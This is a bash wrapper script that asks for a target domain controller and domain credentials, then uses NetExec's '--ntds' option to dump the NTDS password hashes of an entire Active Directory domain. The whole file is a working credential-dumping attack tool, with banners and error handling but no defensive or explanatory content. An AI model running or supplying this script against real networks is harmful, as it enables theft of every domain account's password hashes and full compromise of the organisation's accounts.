#!/usr/bin/env bash

set -Eeuo pipefail
umask 077

# ============================================================
# NTDS Hash Collection
# ============================================================

if ! command -v nxc >/dev/null 2>&1; then
    echo "[!] NetExec (nxc) is not installed."
    echo "[!] Install NetExec before running this script."
    exit 1
fi

echo "=========================================="
echo "     NTDS HASH COLLECTION"
echo "=========================================="
echo

read -r -p "Target domain or DC: " DOMAIN
if [[ -z "$DOMAIN" ]]; then
    echo "[!] Target domain or DC cannot be empty."
    exit 1
fi

read -r -p "Domain username: " ACCOUNT
if [[ -z "$ACCOUNT" ]]; then
    echo "[!] Domain username cannot be empty."
    exit 1
fi

read -r -s -p "Domain password: " PASSWORD
echo
if [[ -z "$PASSWORD" ]]; then
    echo "[!] Domain password cannot be empty."
    exit 1
fi

echo
echo "=========================================="
echo " COLLECTION CONFIGURATION"
echo "=========================================="
echo "Target:   $DOMAIN"
echo "Username: $ACCOUNT"
echo

echo "[*] Starting NTDS dump..."

set +e
nxc smb "$DOMAIN" -u "$ACCOUNT" -p "$PASSWORD" --ntds
STATUS=$?
set -e

unset PASSWORD

echo
if [[ $STATUS -ne 0 ]]; then
    echo "[!] NTDS collection failed."
    echo "[!] Check credentials, network connectivity, DNS, and permissions."
    exit "$STATUS"
fi

echo "=========================================="
echo " COLLECTION COMPLETED"
echo "=========================================="
echo
echo "[+] NTDS collection finished."